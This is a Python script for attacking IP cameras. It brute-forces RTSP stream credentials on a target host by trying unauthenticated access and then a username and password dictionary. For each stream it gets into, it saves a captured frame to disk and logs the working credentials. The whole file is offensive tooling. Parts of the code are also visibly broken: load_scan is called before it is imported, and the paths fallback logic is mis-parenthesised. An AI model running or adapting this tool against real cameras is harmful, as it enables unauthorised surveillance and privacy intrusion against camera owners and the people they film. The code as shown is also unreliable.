#!/usr/bin/env python3
"""RTSP weak credential prober and frame capturer."""

import argparse
import logging
import os
import time
from typing import List, Optional, Tuple

import cv2

from camera_loader import RTSPCamera
from config import RTSPConfig, load_rtsp

logger = logging.getLogger(__name__)


class RTSPGrabber:
    """Probes RTSP streams for weak/default credentials."""

    def __init__(self, target: str, port: int = 554, paths: List[str] = None, config: RTSPConfig = None):
        self.target = target
        self.port = port
        self.paths = paths or config.default_paths if config else ["/live/ch00_0"]
        self.config = config or load_rtsp()
        self.found_streams: List[str] = []

    def check_stream(self, url: str) -> Tuple[bool, Optional[str]]:
        """Try to capture one frame from a stream URL."""
        try:
            with RTSPCamera(url, reconnect_interval=2, buffer_size=1) as cam:
                for _ in range(30):
                    if cam.is_opened():
                        break
                    time.sleep(0.5)

                if not cam.is_opened():
                    return False, None

                ret, frame = cam.read()
                if ret and frame is not None and frame.size > 0:
                    timestamp = int(time.time() * 1000)
                    filename = f"capture_{self.target.replace('.', '_')}_{timestamp}.jpg"
                    cv2.imwrite(filename, frame)
                    return True, filename
        except Exception as e:
            logger.debug("Stream check failed for %s: %s", url.split('@')[-1], e)

        return False, None

    def brute_force(self):
        """Probe paths with no-auth, known creds, then credential dictionary."""
        logger.info("Starting RTSP brute force on %s:%s", self.target, self.port)

        found_cred: Optional[Tuple[str, str]] = None

        for path in self.paths:
            logger.info("Testing path: %s", path)

            # 1. No auth
            url = f"rtsp://{self.target}:{self.port}{path}"
            success, filename = self.check_stream(url)
            if success:
                logger.info("Found OPEN stream (No Auth): %s", url)
                self.found_streams.append(url)
                continue

            # 2. Reuse previously found credentials
            if found_cred:
                user, pwd = found_cred
                auth_str = f"{user}:{pwd}" if pwd else user
                url = f"rtsp://{auth_str}@{self.target}:{self.port}{path}"
                success, filename = self.check_stream(url)
                if success:
                    logger.info("Found stream with known creds: %s", url)
                    self.found_streams.append(url)
                    continue

            # 3. Credential dictionary
            for user in self.config.usernames:
                if success:
                    break
                for pwd in self.config.passwords:
                    if found_cred and (user, pwd) == found_cred:
                        continue
                    auth_str = f"{user}:{pwd}" if pwd else user
                    url = f"rtsp://{auth_str}@{self.target}:{self.port}{path}"
                    safe_url = f"rtsp://{user}:****@{self.target}:{self.port}{path}"
                    logger.info("Trying: %s", safe_url)

                    success, filename = self.check_stream(url)
                    if success:
                        logger.info("Credentials found: %s / %s", user, pwd)
                        self.found_streams.append(url)
                        found_cred = (user, pwd)
                        break

    def run(self):
        self.brute_force()
        if self.found_streams:
            logger.info("Found accessible streams:")
            for stream in self.found_streams:
                logger.info("  - %s", stream)
        else:
            logger.info("No accessible streams found with provided dictionary.")


if __name__ == "__main__":
    logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

    cfg = load_rtsp()
    cfg_scan = load_scan()
    # Re-import scan config for target IP
    from config import load_scan as _ls
    scan_cfg = _ls()

    parser = argparse.ArgumentParser(description="RTSP Stream Grabber")
    parser.add_argument("--target", default=scan_cfg.target, help="Target IP address")
    parser.add_argument("--port", type=int, default=cfg_scan.rtsp_port, help="RTSP port")
    args = parser.parse_args()

    grabber = RTSPGrabber(args.target, args.port, config=cfg)
    grabber.run()
